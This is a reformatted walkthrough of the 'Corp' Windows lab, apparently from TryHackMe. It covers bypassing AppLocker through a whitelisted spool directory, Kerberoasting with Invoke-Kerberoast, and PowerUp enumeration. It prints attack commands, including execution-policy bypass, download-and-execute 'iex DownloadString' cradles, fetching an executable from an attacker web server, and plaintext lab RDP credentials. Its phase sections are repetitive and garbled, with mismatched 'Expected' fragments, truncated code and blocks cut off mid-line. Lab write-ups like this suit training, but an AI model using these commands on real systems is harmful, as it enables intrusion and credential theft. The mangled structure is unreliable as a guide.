# Corp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-154AFAAFE4DC5D44`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Corp.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Corp.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `hash_cracking`
**Platform:** Unknown
**Difficulty:** 

## Description

In this room you will learn the following: Windows Forensics Basics of kerberoasting AV Evading Applocker Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. Answer the questions below Deploy the windows machine, you will be able to control this in your browser. However if you prefer to use your own RDP client, the credentials are below. Username: corp\dark Password: <REDACTED_SECRET>

## Concept

In this room you will learn the following: Windows Forensics Basics of kerberoasting AV Evading Applocker Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. Answer the questions below Deploy the windows machine, you will be able to control this in your browser. However if you prefer to use your own RDP client, the credentials are below. Username: corp\dark Password: <REDACTED_SECRET>

## Objective

Reproduce the documented solution for Corp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Deploy the Windows machine
- Bypassing Applocker
- Kerberoasting
- Kerberoasting (command 2)

## Tools

wget, python, strings, file, hashcat, john

## Phases

### analysis: Deploy the Windows machine

In this room you will learn the following: Windows Forensics Basics of kerberoasting AV Evading Applocker Please note that this machine does not respond to ping (ICMP) and may take a few minutes to boot up. Answer the questions below Deploy the windows machine, you will be able to control this in your browser. However if you prefer to use your own RDP client, the credentials are below. Username: corp\dark Password: <REDACTED_SECRET>

**Expected:** ┌──(kali㉿kali)-[~]
└─$ xfreerdp /u:dark /p:'_QuejVudId6' /v:{target_ip} /size:85% 
[14:39:54:545] [50855:50860] [WARN][com.freerdp.crypto] - Certificate verification failure 'self-signed certificate (18)' at stack position 0
[14:39:54:545] [50855:50860] [WARN][com.freerdp.crypto] - CN = omega.corp.local
[14:39:58:893] [50855:50860] [INFO][com.freerdp.gdi] - Local framebuffer format  PIXEL_FORMAT_BGRX32
[14:39:58:893] [50855:50860] [INFO][com.freerdp.gdi] - Remote framebuffer format PIXEL_FORMAT_BGRA32
[14:39:58:081] [50855:50860] [INFO][com.freerdp.channels.rdpsnd.client] - [static] Loaded fake backend for rdpsnd
[14:39:58:081] [50855:50860] [INFO][com.freerdp.channels.drdynvc.client] - Loading Dynamic Virtual Channel rdpgfx

### exploitation: Bypassing Applocker

AppLocker is an application whitelisting technology introduced with Windows 7. It allows restricting which programs users can execute based on the programs path, publisher and hash. You will have noticed with the deployed machine, you are unable to execute your own binaries and certain functions on the system will be restricted. There are many ways to bypass AppLocker. If AppLocker is configured with default AppLocker rules, we can bypass it by placing our executable in the following directory:

```text
┌──(kali㉿kali)-[~]
└─$ mkdir corp
                                                                                                                                 
┌──(kali㉿kali)-[~]
└─$ cd corp     
                                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└─$ ls
                                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└─$ nano hello.c              
                                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└─$ cat hello.c      
#include

int main() {
        printf("Hello world!");
        return 0;
}

┌──(kali㉿kali)-[~/corp]
└─$ x86_64-w64-mingw32-gcc hello.c -o hello.exe                            
                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└─$ ls
hello.c  hello.exe

┌──(kali㉿kali)-[~/corp]
└─$ python3 -m http.server   
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...

go to c:\windows\system32 then execute cmd cz cannot search cmd

Microsoft Windows [Version 10.0.17763.737]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\System32>whoami
corp\dark

C:\Windows\System32>powershell -ex bypass
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Windows\System32> powershell -c "Invoke-WebRequest -Uri 'http://{target_ip}:8000/hello.exe' -OutFile 'C:\Windows\System32\spool\drivers\color\hello.exe'"

Now, execute the program: 

C:\Windows\System32>cd c:\Windows\System32\spool\drivers\color

c:\Windows\System32\spool\drivers\color>.\hello.exe
Hello world!

It worked because the program was executed in a whitelisted location. Now, if we copy the executable to the user’s desktop, and try to execute it, it will be blocked. 

c:\Windows\System32\spool\drivers\color>copy hello.exe c:\users\dark\desktop
        1 file(s) copied.

c:\Windows\System32\spool\drivers\color>cd \users\dark\desktop

c:\Users\dark\Desktop>hello.exe
This program is blocked by group policy. For more information, contact your system administrator.

c:\Users\dark\Desktop>more \Users\dark\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
ls
dir
Get-Content test
<REDACTED_FLAG>
iex(new-object net.webclient).DownloadString('http://127.0.0.1/test.ps1')
cls
exit
powershell -c "Invoke-WebRequest -Uri 'http://{target_ip}:8000/hello.exe' -OutFile 'C:\Windows\System32\spool\drivers\color\hello.exe'"
cd c:\Windows\System32\spool\drivers\color
dir
hello.exe
\.hello.exe
```

### analysis: Kerberoasting

It is important you understand how Kerberous actually works in order to know how to exploit it. Watch the video below. https://youtu.be/LmbP-XD1SC8 Kerberos is the authentication system for Windows and Active Directory networks. There are many attacks against Kerberos, in this room we will use a Powershell script to request a service ticket for an account and acquire a ticket hash. We can then crack this hash to get access to another user account! Lets first enumerate Windows. If we run setspn -

Documented artifact:
c:\Users\dark\Desktop>setspn -T medin -Q */*
Ldap Error(0x51 -- Server Down): ldap_connect
Failed to retrieve DN for domain "medin" : 0x00000051
Warning: No valid targets specified, reverting to current domain.
CN=OMEGA,OU=Domain Controllers,DC=corp,DC=local
        Dfsr-12F9A27C-BF97-4787-9364-D31B6C55EB04/omega.corp.local
        ldap/omega.corp.local/ForestDnsZones.corp.local
        ldap/omega.corp.local/DomainDnsZones.corp.local
        TERMSRV/OMEGA
        TERMSRV/omega.corp.local
        DNS/omega.corp.local
        GC/omega.corp.local/corp.local
        RestrictedKrbHost/omega.corp.local
        RestrictedKrbHost/OMEGA
        RPC/7c4e4bec-1a37-4379-955f-a0475cd78a5d._msdcs.corp.local
        HOST/OMEGA/CORP
        HOST/omega.corp.local/CORP
        HOST/OMEGA
        HOST/omega.corp.local
        HOST/omega.corp.local/corp.local
        E3514235-4B06-11D1-AB04-00C04FC2DCD2/7c4e4bec-1a37-4379-955f-a0475cd78a5d/corp.local
        ldap/OMEGA/CORP

**Expected:** OutputFormat hashcat ​ |fl You should get a SPN ticket.

### analysis: Kerberoasting (command 2)

It is important you understand how Kerberous actually works in order to know how to exploit it. Watch the video below. https://youtu.be/LmbP-XD1SC8 Kerberos is the authentication system for Windows and Active Directory networks. There are many attacks against Kerberos, in this room we will use a Powershell script to request a service ticket for an account and acquire a ticket hash. We can then crack this hash to get access to another user account! Lets first enumerate Windows. If we run setspn -

Documented artifact:
┌──(kali㉿kali)-[~/corp]
└─$ wget https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Kerberoast.ps1
--2022-09-28 16:59:25--  https://raw.githubusercontent.com/EmpireProject/Empire/master/data/module_source/credentials/Invoke-Kerberoast.ps1
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... {target_ip}, {target_ip}, {target_ip}, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|{target_ip}|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 46848 (46K) [text/plain]
Saving to: ‘Invoke-Kerberoast.ps1’

Invoke-Kerberoast.ps1            100%[=======================================================>]  45.75K  --.-KB/s    in 0.01s   

2022-09-28 16:59:26 (3.11 MB/s) - ‘Invoke-Kerberoast.ps1’ saved [46848/46848]

                                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└

**Expected:** OutputFormat hashcat ​ |fl You should get a SPN ticket.

### analysis: Kerberoasting (command 3)

It is important you understand how Kerberous actually works in order to know how to exploit it. Watch the video below. https://youtu.be/LmbP-XD1SC8 Kerberos is the authentication system for Windows and Active Directory networks. There are many attacks against Kerberos, in this room we will use a Powershell script to request a service ticket for an account and acquire a ticket hash. We can then crack this hash to get access to another user account! Lets first enumerate Windows. If we run setspn -

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ xfreerdp /u:'fela' /p:'rubenF124' /v:{target_ip} /size:85%

<REDACTED_FLAG>

**Expected:** OutputFormat hashcat ​ |fl You should get a SPN ticket.

### privilege_escalation: Privilege Escalation

We will use a PowerShell enumeration script to examine the Windows machine. We can then determine the best way to get Administrator access. We will run PowerUp.ps1 for the enumeration. Lets load PowerUp1.ps1 into memory. iex​(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerUp/PowerUp.ps1') The script has identified several ways to get Administrator access. The first being to bypassUAC and the second is UnattendedPath. We will be

**Expected:** ┌──(kali㉿kali)-[~/corp]
└─$ wget https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerUp/PowerUp.ps1                          
--2022-09-28 17:10:30--  https://raw.githubusercontent.com/PowerShellEmpire/PowerTools/master/PowerUp/PowerUp.ps1
Resolving raw.githubusercontent.com (raw.githubusercontent.com)... {target_ip}, {target_ip}, {target_ip}, ...
Connecting to raw.githubusercontent.com (raw.githubusercontent.com)|{target_ip}|:443... connected.
HTTP request sent, awaiting response... 200 OK
Length: 494860 (483K) [text/plain]
Saving to: ‘PowerUp.ps1’

PowerUp.ps1                      100%[=======================================================>] 483.26K  --.-KB/s    in 0.05s   

2022-09-28 17:10:31 (9.51 MB/s) - ‘PowerUp.ps1’ saved [494860/494860]

                                                                                                                                 
┌──(kali㉿kali)-[~/corp]
└─$ ls
hash.txt  hello.c  hello.exe  Invoke-Kerber

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Corp.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Corp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
